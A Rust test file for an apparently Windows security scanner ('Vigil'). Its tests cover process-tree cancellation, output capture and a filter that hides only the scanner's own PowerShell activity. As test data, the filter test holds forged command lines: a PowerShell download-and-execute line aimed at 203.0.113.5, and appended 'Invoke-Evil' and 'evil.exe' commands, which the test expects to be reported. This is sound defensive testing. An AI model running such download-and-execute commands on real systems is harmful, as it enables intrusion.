use crate::lenient::{Get, list};
use std::path::PathBuf;
use std::process::Command;
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use super::powershell::*;
use super::*;

/// `cmd /c "start /b ping -n 47 … & …"`: cmd starts a grandchild that inherits the output
/// pipes and outlives it. Without the job, reading the output would wait ~47 s.
#[cfg(windows)]
fn shim_with_grandchild(tail: &str) -> Command {
    let system = PathBuf::from(std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into())).join("System32");
    let mut command = Command::new(system.join("cmd.exe"));
    command.args([
        "/d",
        "/c",
        &format!(
            "start /b {} -n 47 127.0.0.1 >nul & {tail}",
            system.join("PING.EXE").display()
        ),
    ]);
    command
}

#[cfg(windows)]
#[test]
fn cancelling_ends_the_whole_process_tree() {
    let cancel = std::sync::Arc::new(AtomicBool::new(false));
    let flag = std::sync::Arc::clone(&cancel);
    let stopper = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(800));
        flag.store(true, Ordering::Relaxed);
    });
    let started = Instant::now();
    let ping = shim_with_grandchild("ping -n 47 127.0.0.1 >nul");
    let result = run_child(ping, None, Duration::from_secs(120), &cancel);
    let _ = stopper.join();
    assert!(matches!(result, Err(ChildError::Cancelled)));
    assert!(started.elapsed() < Duration::from_secs(8), "{:?}", started.elapsed());
}

#[cfg(windows)]
#[test]
fn a_grandchild_left_running_does_not_hold_the_output() {
    let started = Instant::now();
    let shim = shim_with_grandchild("echo finished");
    let finished = run_child(shim, None, Duration::from_secs(120), &AtomicBool::new(false));
    assert!(started.elapsed() < Duration::from_secs(8), "{:?}", started.elapsed());
    let finished = finished.ok().expect("ran");
    assert!(String::from_utf8_lossy(&finished.stdout).contains("finished"));
}

/// A pipe another process keeps open does not lose what the child already wrote.
#[test]
fn output_that_arrived_is_kept_when_the_pipe_stays_open() {
    let (reader, mut writer) = std::io::pipe().expect("pipe");
    let output = Output::read(Some(reader));
    std::io::Write::write_all(&mut writer, b"VIGIL-JSON:{}\n").expect("written");
    let started = Instant::now();
    assert_eq!(output.finish(Duration::from_millis(500)), b"VIGIL-JSON:{}\n");
    assert!(started.elapsed() >= Duration::from_millis(400), "it waited for the end");
    drop(writer);
    assert!(
        Output::read(None::<std::io::Empty>)
            .finish(Duration::from_secs(20))
            .is_empty()
    );
}

#[cfg(windows)]
#[test]
fn a_timeout_ends_the_whole_process_tree() {
    let started = Instant::now();
    let shim = shim_with_grandchild("ping -n 47 127.0.0.1 >nul");
    let result = run_child(shim, None, Duration::from_millis(800), &AtomicBool::new(false));
    assert!(matches!(result, Err(ChildError::Timeout)));
    assert!(started.elapsed() < Duration::from_secs(8), "{:?}", started.elapsed());
}

#[test]
fn collector_scripts_are_ascii() {
    // Windows PowerShell 5.1 reads scripts without a BOM using the ANSI code page.
    for (name, body) in SCRIPTS {
        assert!(body.is_ascii(), "{name}.ps1 must stay pure ASCII");
    }
}

#[test]
fn collectors_are_composed_with_their_helpers_and_the_mark() {
    for (name, _) in SCRIPTS.iter().filter(|(name, _)| *name != "_common") {
        let text = collector_text(name).expect("composed");
        assert!(text.starts_with(&format!("# {}", self_mark())), "{name}");
        assert!(text.contains("function Write-Result"), "{name}");
        assert!(!text.contains(INCLUDE_LINE), "{name}");
        assert!(text.is_ascii(), "{name}");
    }
    assert!(collector_text("nope").is_err());
    let boot = bootstrap();
    assert!(boot.contains(&self_mark()));
    assert!(!boot.contains('"'), "one command-line argument: no double quotes");
}

const COMMAND_2_6: &str = "-NoLogo -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \
    $VigilMark='VigilCollector-0a77a6b10c22';$t=[Console]::In.ReadToEnd();$k=$t.IndexOf('<#VIGIL-INPUT#>');\
    $global:VigilInput=@();if($k -ge 0){$b=$t.Substring($k+15).Trim();if($b){$global:VigilInput=@([Text.Encoding]::UTF8.\
    GetString([Convert]::FromBase64String($b)).Split([char]10)|Where-Object {$_})};$t=$t.Substring(0,$k)};\
    $a=@{};Get-ChildItem Env:PC_ARG_* | ForEach-Object {$a[$_.Name.Substring(7)]=$_.Value};\
    $null=& ([scriptblock]::Create($t)) @a";

/// Prints what the next release has to add to `PUBLISHED_HASHES` (with `--nocapture`).
#[test]
fn own_hashes_are_all_different() {
    let hashes = own_hashes();
    println!("{hashes:#?}");
    let unique: std::collections::HashSet<&String> = hashes.iter().collect();
    assert_eq!(unique.len(), hashes.len());
    assert!(hashes.iter().all(|h| h.len() == 64));
}

/// The events collector leaves out only Vigil's exact command line and the exact text of its
/// scripts: a forged mark, an extra command or another program is reported.
#[cfg(windows)]
#[test]
fn only_vigils_exact_powershell_is_left_out_of_the_events() {
    let events = SCRIPTS
        .iter()
        .find(|(name, _)| *name == "events")
        .map(|(_, body)| *body)
        .unwrap_or_default();
    let start = events.find("# <self-filter>").expect("start marker");
    let end = events.find("# </self-filter>").expect("end marker");
    let block = &events[start..end];
    let ps = powershell_path().display().to_string();
    let boot = bootstrap();
    let mark = self_mark();
    let script = collector_text("events").expect("events");
    let own = format!("\"{ps}\" -NoLogo -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \"{boot}\"");
    let cases: Vec<(&str, String, &str, &str)> = vec![
        // (kind, text, time, expected)
        ("cmd", own.clone(), "", "1"),
        ("cmd", own.replace(&mark, "VigilCollector-0123456789ab"), "", "1"),
        // The command line of 2.6.0, still in the logs after an update.
        ("cmd", format!("{ps} {COMMAND_2_6}"), "", "1"),
        ("cmd", format!("{ps} {COMMAND_2_6};Invoke-Evil"), "", "0"),
        (
            "cmd",
            format!("{own} ; Start-Process C:\\Users\\jdoe\\evil.exe"),
            "",
            "0",
        ),
        (
            "cmd",
            format!(
                "\"{ps}\" -NoProfile -Command \"$VigilMark='{mark}'; iex (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')\""
            ),
            "",
            "0",
        ),
        (
            "cmd",
            format!(
                "C:\\Users\\jdoe\\powershell.exe -NoLogo -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \"{boot}\""
            ),
            "",
            "0",
        ),
        ("text", script.clone(), "", "1"),
        ("text", format!("{}\r\n", script.replace('\n', "\r\n")), "", "1"),
        ("text", format!("{script}\nInvoke-Evil"), "", "0"),
        ("text", format!("# {mark}\nInvoke-Evil"), "", "0"),
        (
            "earlier",
            "# VigilCollector-0123456789ab\nInvoke-Evil".into(),
            "2026-12-30T10:00:00Z",
            "0",
        ),
        (
            "earlier",
            "# VigilCollector-0123456789ab\nInvoke-Evil".into(),
            "2026-11-20T10:00:00Z",
            "1",
        ),
        (
            "earlier",
            r"C:\Users\jdoe\AppData\Local\Temp\vigil-scan\ps-0123456789abcdef\events.ps1".into(),
            "2026-11-20T10:00:00Z",
            "1",
        ),
        (
            "earlier",
            r"C:\Users\jdoe\AppData\Local\Temp\vigil-scan\ps-0123456789abcdef\events.ps1".into(),
            "2026-12-30T10:00:00Z",
            "0",
        ),
    ];
    // Every value travels in an environment variable: nothing from the test is in the script text.
    let mut script =
        String::from("$SelfPowerShell = $env:PC_PS; $SelfHashes = $env:PC_HASHES; $EarlierBefore = $env:PC_EARLIER\n");
    script.push_str(block);
    script.push_str(
        "\nfor ($i = 0; $i -lt [int]$env:PC_N; $i++) {\n\
         $kind = [Environment]::GetEnvironmentVariable(\"PC_K$i\"); $text = [Environment]::GetEnvironmentVariable(\"PC_T$i\")\n\
         $time = [Environment]::GetEnvironmentVariable(\"PC_W$i\")\n\
         $r = switch ($kind) { 'cmd' { Test-OwnCommand $text } 'text' { Test-OwnText $text } \
         'earlier' { Test-Earlier $text ([DateTime]::Parse($time, [Globalization.CultureInfo]::InvariantCulture, [Globalization.DateTimeStyles]::AdjustToUniversal)) } }\n\
         if ($r) { 'R1' } else { 'R0' } }\n",
    );
    let mut command = Command::new(powershell_path());
    vigil_sys::paths::apply_child_env(&mut command);
    command
        .args([
            "-NoLogo",
            "-NoProfile",
            "-NonInteractive",
            "-ExecutionPolicy",
            "Bypass",
            "-Command",
            "& ([scriptblock]::Create([Console]::In.ReadToEnd()))",
        ])
        .env("PC_PS", &ps)
        .env("PC_HASHES", own_hashes().join(","))
        .env("PC_EARLIER", FILE_COLLECTORS_BEFORE)
        .env("PC_N", cases.len().to_string())
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped());
    for (i, (kind, text, time, _)) in cases.iter().enumerate() {
        command
            .env(format!("PC_K{i}"), kind)
            .env(format!("PC_T{i}"), text)
            .env(format!("PC_W{i}"), time);
    }
    let mut child = command.spawn().expect("powershell");
    if let Some(mut stdin) = child.stdin.take() {
        use std::io::Write;
        stdin.write_all(script.as_bytes()).expect("script");
    }
    let out = child.wait_with_output().expect("output");
    let text = String::from_utf8_lossy(&out.stdout);
    let got: Vec<&str> = text.lines().filter_map(|l| l.trim().strip_prefix('R')).collect();
    let expected: Vec<&str> = cases.iter().map(|c| c.3).collect();
    assert_eq!(got, expected, "{text}");
}

#[test]
fn the_result_is_the_last_marked_line() {
    let out = b"WARNING: something\r\nVIGIL-JSON:{\"a\":1}\r\nnoise\nVIGIL-JSON:{\"b\":2}\n";
    assert_eq!(result_json(out), Some(&b"{\"b\":2}"[..]));
    assert_eq!(result_json(b"no marker here"), None);
    assert_eq!(result_json(b"VIGIL-JSON:[1]"), Some(&b"[1]"[..]));
    // Data that quotes the marker (a script in the event log) does not cut the result short.
    let quoted = br#"{"script":"\nVIGIL-JSON:\" + $json"}"#;
    let out = [&b"\nVIGIL-JSON:"[..], quoted, b"\n"].concat();
    assert_eq!(result_json(&out), Some(&quoted[..]));
}

#[test]
#[ignore = "a real read-only scan: run by hand"]
fn every_collector_runs_and_answers() {
    let cancel = AtomicBool::new(false);
    let lines = Mutex::new(Vec::new());
    let progress = |line: &str| {
        if let Ok(mut lines) = lines.lock() {
            lines.push(line.to_string());
        }
    };
    let raw = collect_all(7, &progress, &cancel);
    let lines = lines.into_inner().unwrap_or_default();
    // Counts only: no data from this computer is printed.
    for (name, _) in jobs() {
        let ok = lines
            .iter()
            .any(|l| l.trim_start().starts_with("ok ") && l.contains(job_label(name)));
        println!("{name:<20} {}", if ok { "ok" } else { "FAILED" });
    }
    let failed: Vec<&String> = lines.iter().filter(|l| l.trim_start().starts_with('!')).collect();
    assert!(failed.is_empty(), "{failed:?}");
    assert!(!list(raw.at("processes")).is_empty());
    assert!(raw.at("events").is_object());
    // The collectors' own PowerShell (this run's included) never shows up as a finding.
    let mark = self_mark();
    let events = raw.at("events");
    for entry in list(events.at("ps_commands"))
        .iter()
        .chain(list(events.at("ps_scriptblocks")).iter())
    {
        let text = entry.to_string();
        assert!(!text.contains(&mark), "own activity listed");
    }
}
